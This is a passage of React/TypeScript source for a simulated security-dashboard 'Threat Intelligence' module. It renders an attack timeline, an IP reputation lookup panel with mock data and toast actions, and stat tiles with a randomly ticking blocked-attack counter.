            : ev.severity === "low" ? "#22e3ff"
            : "#8b5cff";
          return (
            <motion.li
              key={ev.id}
              initial={{ opacity: 0, x: -8 }}
              animate={{ opacity: 1, x: 0 }}
              transition={{ delay: 0.06 * i }}
              className="relative mb-4 pl-9 last:mb-0"
            >
              <span
                className="absolute left-2 top-1 flex h-3.5 w-3.5 items-center justify-center rounded-full ring-2 ring-background"
                style={{ background: sevColor, boxShadow: `0 0 8px ${sevColor}` }}
              >
                <span className="sr-only">{sevMeta.label}</span>
              </span>
              <div className="flex items-baseline gap-2">
                <span className="font-mono text-[10px] tabular-nums text-muted-foreground">{ev.time}</span>
                <span className="font-mono text-xs font-semibold text-foreground">{ev.title}</span>
              </div>
              <p className="mt-0.5 text-xs text-muted-foreground text-pretty">{ev.detail}</p>
            </motion.li>
          );
        })}
      </ol>
    </GlassCard>
  );
}

/* ------------------------------------------------------------------ */
/* Sub-component: IP Intelligence                                     */
/* ------------------------------------------------------------------ */

function IpIntelPanel() {
  const [ip, setIp] = useState("185.220.101.42");
  const [submitted, setSubmitted] = useState("185.220.101.42");
  const [loading, setLoading] = useState(false);

  const intel = useMemo(() => generateIpIntel(submitted), [submitted]);

  const handleLookup = (e: React.FormEvent) => {
    e.preventDefault();
    const v = ip.trim();
    if (!v) {
      toast.error("Enter an IP or ASN to look up.");
      return;
    }
    setLoading(true);
    // Faux network latency for realism
    setTimeout(() => {
      setSubmitted(v);
      setLoading(false);
      toast.success(`Intel resolved for ${v}`);
    }, 450);
  };

  const repColor =
    intel.reputation >= 70 ? "#00ffa3" : intel.reputation >= 40 ? "#ffb020" : "#ff3860";

  return (
    <GlassCard className="p-5">
      <div className="mb-4 flex flex-wrap items-center justify-between gap-2">
        <div className="flex items-center gap-2">
          <Network className="h-4 w-4 accent-cyan" />
          <h3 className="font-mono text-sm font-semibold tracking-wide">IP INTELLIGENCE</h3>
        </div>
        <span className="font-mono text-[10px] uppercase tracking-wider text-muted-foreground">
          AbuseIPDB · GreyNoise
        </span>
      </div>

      <form onSubmit={handleLookup} className="mb-4 flex flex-col gap-2 sm:flex-row">
        <div className="relative flex-1">
          <Search className="absolute left-3 top-1/2 h-3.5 w-3.5 -translate-y-1/2 text-muted-foreground" aria-hidden />
          <Input
            value={ip}
            onChange={(e) => setIp(e.target.value)}
            placeholder="Lookup IP or ASN (e.g. 185.220.101.42 or AS14061)"
            className="pl-9 font-mono text-sm"
            aria-label="IP or ASN to look up"
            inputMode="text"
            autoCapitalize="off"
            autoCorrect="off"
            spellCheck={false}
          />
        </div>
        <Button
          type="submit"
          disabled={loading}
          className="gap-1.5 bg-gradient-to-r from-cyan-500/90 to-fuchsia-500/90 text-black hover:from-cyan-400 hover:to-fuchsia-400"
        >
          {loading ? <RefreshCw className="h-3.5 w-3.5 animate-spin" /> : <Search className="h-3.5 w-3.5" />}
          Lookup
        </Button>
      </form>

      <div className="grid gap-4 sm:grid-cols-[auto_1fr]">
        {/* Reputation gauge */}
        <div className="flex flex-col items-center justify-center rounded-lg border border-white/10 bg-white/[0.02] p-4">
          <div className="relative h-24 w-24">
            <svg viewBox="0 0 100 100" className="-rotate-90">
              <circle cx="50" cy="50" r="42" fill="none" stroke="rgba(255,255,255,0.08)" strokeWidth="8" />
              <motion.circle
                cx="50" cy="50" r="42"
                fill="none"
                stroke={repColor}
                strokeWidth="8"
                strokeLinecap="round"
                strokeDasharray={2 * Math.PI * 42}
                initial={{ strokeDashoffset: 2 * Math.PI * 42 }}
                animate={{ strokeDashoffset: 2 * Math.PI * 42 * (1 - intel.reputation / 100) }}
                transition={{ duration: 0.9, ease: "easeOut" }}
                style={{ filter: `drop-shadow(0 0 6px ${repColor}99)` }}
              />
            </svg>
            <div className="absolute inset-0 flex flex-col items-center justify-center">
              <span className="font-mono text-xl font-bold tabular-nums" style={{ color: repColor }}>
                {intel.reputation}
              </span>
              <span className="font-mono text-[9px] uppercase tracking-wider text-muted-foreground">rep</span>
            </div>
          </div>
          <Pill
            tone={intel.riskLabel === "Malicious" ? "red" : intel.riskLabel === "Suspicious" ? "amber" : "emerald"}
            className="mt-2"
          >
            {intel.riskLabel}
          </Pill>
        </div>

        {/* Intel fields */}
        <div className="grid grid-cols-2 gap-x-4 gap-y-2 font-mono text-xs">
          <Field label="IP ADDRESS" value={intel.ip} mono accent />
          <Field label="ABUSE CONFIDENCE" value={`${intel.abuseConfidence}%`} accent={intel.abuseConfidence >= 75 ? "red" : "amber"} />
          <Field label="COUNTRY" value={`${flagEmoji(intel.countryCode)} ${intel.country} (${intel.countryCode})`} />
          <Field label="ASN" value={intel.asn} mono />
          <Field label="ORGANIZATION" value={intel.org} />
          <Field label="OPEN PORTS" value={intel.openPorts.join(", ")} mono />
          <Field label="FIRST SEEN" value={intel.firstSeen} />
          <Field label="LAST SEEN" value={intel.lastSeen} />
        </div>
      </div>

      {/* Associated attack types */}
      <div className="mt-4">
        <p className="mb-1.5 font-mono text-[10px] uppercase tracking-wider text-muted-foreground">
          Associated attack vectors
        </p>
        <div className="flex flex-wrap gap-1.5">
          {intel.attackTypes.map((t) => {
            const Icon = TYPE_ICON[t];
            return (
              <span
                key={t}
                className="inline-flex items-center gap-1.5 rounded-md border border-white/10 bg-white/[0.03] px-2 py-1 font-mono text-[11px]"
                style={{ color: TYPE_COLOR[t] }}
              >
                <Icon className="h-3 w-3" />
                {THREAT_TYPE_LABEL[t]}
              </span>
            );
          })}
        </div>
      </div>

      <div className="mt-4 flex flex-wrap gap-2">
        <Button
          variant="destructive"
          size="sm"
          className="gap-1.5"
          onClick={() => toast.success(`${intel.ip} added to blocklist`, {
            description: "Edge firewall rule pushed to all PoPs.",
          })}
        >
          <Ban className="h-3.5 w-3.5" />
          Block this IP
        </Button>
        <Button
          variant="outline"
          size="sm"
          className="gap-1.5 border-white/10 bg-white/[0.03]"
          onClick={() => toast(`Monitoring ${intel.ip} for 24h`, {
            description: "Will alert on any new request from this source.",
          })}
        >
          <Eye className="h-3.5 w-3.5" />
          Add to watchlist
        </Button>
        <Button
          variant="ghost"
          size="sm"
          className="gap-1.5 text-muted-foreground"
          onClick={() => toast("Incident ticket INC-" + Math.floor(1000 + Math.random() * 9000) + " opened", {
            description: "Routed to SOC Tier 2.",
          })}
        >
          <Siren className="h-3.5 w-3.5" />
          Open incident
        </Button>
      </div>
    </GlassCard>
  );
}

function Field({
  label, value, mono, accent,
}: {
  label: string;
  value: React.ReactNode;
  mono?: boolean;
  accent?: "red" | "amber" | "cyan";
}) {
  const accentClass =
    accent === "red" ? "accent-red"
    : accent === "amber" ? "accent-amber"
    : accent === "cyan" ? "accent-cyan"
    : "";
  return (
    <div className="min-w-0">
      <p className="font-mono text-[9px] uppercase tracking-wider text-muted-foreground">{label}</p>
      <p className={cn("truncate text-foreground/90", mono && "font-mono", accentClass)}>{value}</p>
    </div>
  );
}

/* ------------------------------------------------------------------ */
/* Main: Threat Intelligence module                                   */
/* ------------------------------------------------------------------ */

export function ThreatIntel() {
  const [blockedToday, setBlockedToday] = useState(184320);
  const [window, setWindow] = useState("60s");
  const setGlobalMetrics = useSentinel((s) => s.setGlobalMetrics);

  // Live ticking blocked counter
  useEffect(() => {
    const id = setInterval(() => {
      setBlockedToday((v) => v + Math.floor(Math.random() * 8) + 1);
    }, 1200);
    return () => clearInterval(id);
  }, []);

  // Sync blockedToday to global store occasionally
  useEffect(() => {
    setGlobalMetrics({ blockedToday });
  }, [blockedToday, setGlobalMetrics]);

  return (
    <section className="space-y-6">
      <SectionHeader
        kicker="THREAT // INTELLIGENCE"
        title="Threat Intelligence Engine"
        description="Live attack telemetry streaming from edge PoPs worldwide. Real-time source attribution, payload fingerprinting, and autonomous mitigation."
        icon={Globe2}
        action={
          <div className="flex items-center gap-2">
            <Pill tone="red">
              <span className="pulse-dot inline-block h-1.5 w-1.5 rounded-full bg-current align-middle" />
              LIVE
            </Pill>
            <Select value={window} onValueChange={setWindow}>
              <SelectTrigger
                size="sm"
                className="h-8 w-[120px] border-white/10 bg-white/[0.03] font-mono text-xs"
                aria-label="Time window"
              >
                <Clock className="h-3 w-3 accent-cyan" />
                <SelectValue />
              </SelectTrigger>
              <SelectContent>
                <SelectItem value="60s">Last 60s</SelectItem>
                <SelectItem value="5m">Last 5 min</SelectItem>
                <SelectItem value="1h">Last 1 hour</SelectItem>
                <SelectItem value="24h">Last 24 hours</SelectItem>
              </SelectContent>
            </Select>
          </div>
        }
      />

      {/* Top stat row */}
      <div className="grid grid-cols-1 gap-4 sm:grid-cols-2 xl:grid-cols-4">
        <StatTile
          label="Attacks blocked"
          value={blockedToday.toLocaleString()}
          delta={{ value: "12.4%", positive: true }}
          icon={ShieldX}
          accent="red"
          sub="across all edge PoPs today"
        />
        <StatTile
          label="Blocked rate"
          value="98.2%"
          delta={{ value: "0.4%", positive: true }}
          icon={ShieldCheck}
          accent="emerald"
          sub="of all inbound requests"
        />
        <StatTile
          label="Top attack type"
          value="SQL Injection"
          icon={Database}
          accent="cyan"
          sub="31% of blocked payloads"
        />
        <StatTile
          label="Source countries"
          value={String(GEO_NODES.length + 14)}
          icon={Flag}
          accent="magenta"
          sub="active threat origins"
        />
      </div>

      {/* Main grid: map + live feed */}
      <div className="grid grid-cols-1 gap-4 xl:grid-cols-3">
        <div className="xl:col-span-2">
          <GlobalThreatMap />
        </div>
        <div className="xl:col-span-1">
          <AttackFeed />
        </div>
      </div>

      {/* Analytics + Timeline */}
      <div className="grid grid-cols-1 gap-4 lg:grid-cols-2">
        <AttackAnalytics />
        <AttackTimeline />
      </div>

      {/* IP intelligence */}
      <IpIntelPanel />
    </section>
  );
}
